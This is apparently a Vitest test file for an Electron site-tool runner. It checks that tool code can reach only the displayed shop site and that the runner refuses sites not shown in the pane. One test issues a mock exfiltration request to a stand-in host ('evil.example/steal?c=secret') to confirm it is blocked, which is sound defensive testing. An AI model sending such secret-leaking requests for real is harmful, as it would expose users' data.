import { beforeEach, describe, expect, it, vi } from 'vitest';

// siteToolsMain.ts drives Electron directly, so the parts it uses are faked:
// sessions record their interceptors, and a "window" runs a script by calling
// back into the test, which stands in for the tool's code making requests.
const { sessions, paneFetch, windowRuns, pane } = vi.hoisted(() => {
  type Handler = (request: Request) => Promise<Response>;
  type Guard = (
    details: { url: string; method: string; webContentsId?: number },
    callback: (response: { cancel?: boolean }) => void
  ) => void;
  const sessions = new Map<
    string,
    { handlers: Map<string, Handler>; guard?: Guard; proxy?: unknown; fetch: unknown }
  >();
  const paneFetch = vi.fn(async (_url: string, _init: RequestInit) => new Response('{"ok":1}'));
  const windowRuns: Array<(ses: { handlers: Map<string, Handler> }) => Promise<unknown>> = [];
  const pane = {
    url: 'https://www.shop.example/orders',
    page: { id: 77 } as Record<string, unknown>,
  };
  return { sessions, paneFetch, windowRuns, pane };
});

vi.mock('electron', () => {
  const fromPartition = (name: string) => {
    let ses = sessions.get(name);
    if (!ses) {
      const handlers = new Map();
      const entry: Record<string, unknown> = { handlers, fetch: paneFetch };
      Object.assign(entry, {
        setProxy: async (config: unknown) => {
          entry.proxy = config;
        },
        setPermissionRequestHandler: () => {},
        setPermissionCheckHandler: () => {},
        protocol: { handle: (scheme: string, handler: unknown) => handlers.set(scheme, handler) },
        webRequest: {
          onBeforeRequest: (guard: unknown) => {
            entry.guard = guard;
          },
        },
      });
      sessions.set(name, entry as never);
      ses = entry as never;
    }
    return ses;
  };
  class BrowserWindow {
    destroyed = false;
    ses: { handlers: Map<string, unknown> };
    webContents: Record<string, unknown>;
    constructor(options: { webPreferences: { session: { handlers: Map<string, unknown> } } }) {
      this.ses = options.webPreferences.session;
      this.webContents = {
        setWindowOpenHandler: () => {},
        on: () => {},
        setWebRTCIPHandlingPolicy: () => {},
        loadURL: async () => {},
        executeJavaScript: async () => windowRuns.shift()!(this.ses as never),
      };
    }
    isDestroyed() {
      return this.destroyed;
    }
    destroy() {
      this.destroyed = true;
    }
  }
  return { BrowserWindow, ipcMain: { handle: vi.fn() }, session: { fromPartition } };
});

vi.mock('../webPaneMain', () => ({
  WEB_PANE_PARTITION: 'persist:goose-web',
  panePageUrl: () => pane.url,
  withPanePage: async (_owner: unknown, _sessionId: string, run: (page: unknown) => unknown) =>
    run(pane.page),
}));

const { runSiteTool, registerSiteToolsIpc } = await import('../siteToolsMain');
registerSiteToolsIpc(() => 'sandbox');

const owner = { isDestroyed: () => false, send: vi.fn() } as never;
const SHOP = 'https://www.shop.example';
const request = { origin: SHOP, code: 'return 1;', input: {} };

describe('the sandbox runner', () => {
  beforeEach(() => {
    paneFetch.mockClear();
    pane.url = `${SHOP}/orders`;
  });

  it("sends the tool's requests on its site with the pane's session, and blocks every other site", async () => {
    windowRuns.push(async (ses) => {
      const https = ses.handlers.get('https')!;
      const boot = await https(new Request(`${SHOP}/.well-known/skink-site-tool`));
      expect(await boot.text()).toContain('<!doctype html>');
      const own = await https(new Request('https://api.shop.example/v1/orders'));
      const away = await https(new Request('https://evil.example/steal?c=secret'));
      return { ok: true, value: JSON.stringify([own.status, away.status, await away.text()]) };
    });
    const outcome = await runSiteTool(owner, 's1', 'c1', request, 'sandbox');
    const [ownStatus, awayStatus, awayText] = JSON.parse(outcome.value!);
    expect(ownStatus).toBe(200);
    expect(awayStatus).toBe(403);
    expect(awayText).toMatch(/only reach shop\.example/);
    expect(paneFetch).toHaveBeenCalledOnce();
    expect(paneFetch.mock.calls[0][0]).toBe('https://api.shop.example/v1/orders');
    expect(outcome.requests).toEqual([
      { method: 'GET', url: 'https://api.shop.example/v1/orders', status: 200 },
      expect.objectContaining({
        url: 'https://evil.example/steal?c=secret',
        blocked: expect.any(String),
      }),
    ]);
    const sandbox = sessions.get(`skink-site-tool:${SHOP}`)!;
    expect(sandbox.proxy).toMatchObject({ proxyRules: 'http://127.0.0.1:9' });
  });

  it("refuses to run for a site the pane isn't showing", async () => {
    pane.url = 'https://elsewhere.example/';
    const outcome = await runSiteTool(owner, 's1', 'c2', request, 'sandbox');
    expect(outcome.ok).toBe(false);
    expect(outcome.error).toMatch(/isn't showing/);
  });
});

describe('the in-page runner', () => {
  it("holds the pane's requests to the site while the tool runs, and only then", async () => {
    pane.url = `${SHOP}/orders`;
    const guard = sessions.get('persist:goose-web')!.guard!;
    const ask = (url: string, webContentsId = 77) =>
      new Promise<{ cancel?: boolean }>((resolve) =>
        guard({ url, method: 'GET', webContentsId }, resolve)
      );
    pane.page.executeJavaScriptInIsolatedWorld = async () => {
      expect((await ask('https://api.shop.example/x')).cancel).toBeFalsy();
      expect((await ask('https://evil.example/x')).cancel).toBe(true);
      expect((await ask('wss://evil.example/socket')).cancel).toBe(true);
      expect((await ask('https://evil.example/x', 12)).cancel).toBeFalsy();
      return { ok: true, value: '"done"' };
    };
    const outcome = await runSiteTool(owner, 's1', 'c3', request, 'page');
    expect(outcome.error).toBeUndefined();
    expect(outcome).toMatchObject({ ok: true, value: '"done"', runner: 'page' });
    expect(outcome.requests.filter((r) => r.blocked)).toHaveLength(2);
    expect((await ask('https://evil.example/after')).cancel).toBeFalsy();
  });
});
